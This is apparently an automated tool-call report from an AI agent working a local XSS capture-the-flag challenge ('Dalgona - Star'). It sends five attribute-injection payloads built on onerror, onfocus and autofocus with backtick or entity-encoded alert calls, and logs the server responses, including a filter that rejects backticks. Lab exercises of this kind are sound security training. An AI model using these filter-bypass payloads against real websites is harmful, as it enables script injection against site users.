# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4-1
- **Identifier**: xss_bypass_no_lt_paren
- **Call ID**: 3ENvq0Jy3cRkOqRuR4Nrn0Zw0E5

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32808
concurrent: 5
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 4096
method: GET
paths: |-
    /page?name=" onerror=alert`XSS` autofocus="
    /page?name=" onfocus=alert`XSS` autofocus="
    /page?name=&#34; onerror=alert&#40;'XSS'&#41; autofocus=&#34;
    /page?name=%22%20onerror%3Dalert%60XSS%60%20autofocus%3D%22
    /page?name=" onload=alert`XSS` autofocus="
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/5] /page?name=" onload=alert`XSS` autofocus=" -> Status: 0, Size: 0 bytes
[info] [4/5] /page?name=%22%20onerror%3Dalert%60XSS%60%20autofocus%3D%22 -> Status: 200, Size: 817 bytes
[info] [2/5] /page?name=" onfocus=alert`XSS` autofocus=" -> Status: 0, Size: 0 bytes
[info] [1/5] /page?name=" onerror=alert`XSS` autofocus=" -> Status: 0, Size: 0 bytes
[info] [3/5] /page?name=&#34; onerror=alert&#40;'XSS'&#41; autofocus=&#34; -> Status: 200, Size: 894 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-439405011.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=" onload=alert`XSS` autofocus="
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=" onload=alert`XSS` autofocus=" HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #4 ---
Path: /page?name=%22%20onerror%3Dalert%60XSS%60%20autofocus%3D%22
Status: 200
Size: 817 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:20:28 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '`'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=" onfocus=alert`XSS` autofocus="
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=" onfocus=alert`XSS` autofocus=" HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #1 ---
Path: /page?name=" onerror=alert`XSS` autofocus="
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=" onerror=alert`XSS` autofocus=" HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #3 ---
Path: /page?name=&#34; onerror=alert&#40;'XSS'&#41; autofocus=&#34;
Status: 200
Size: 894 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:20:29 GMT
Content-Length: 894


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name..." >
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=" onload=alert`XSS` autofocus="         0        0         
[info] 4      /page?name=%22%20onerror%3Dalert%60XSS%60%20a...   200      817       
[info] 2      /page?name=" onfocus=alert`XSS` autofocus="        0        0         
[info] 1      /page?name=" onerror=alert`XSS` autofocus="        0        0         
[info] 3      /page?name=&#34; onerror=alert&#40;'XSS'&#41;...   200      894       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
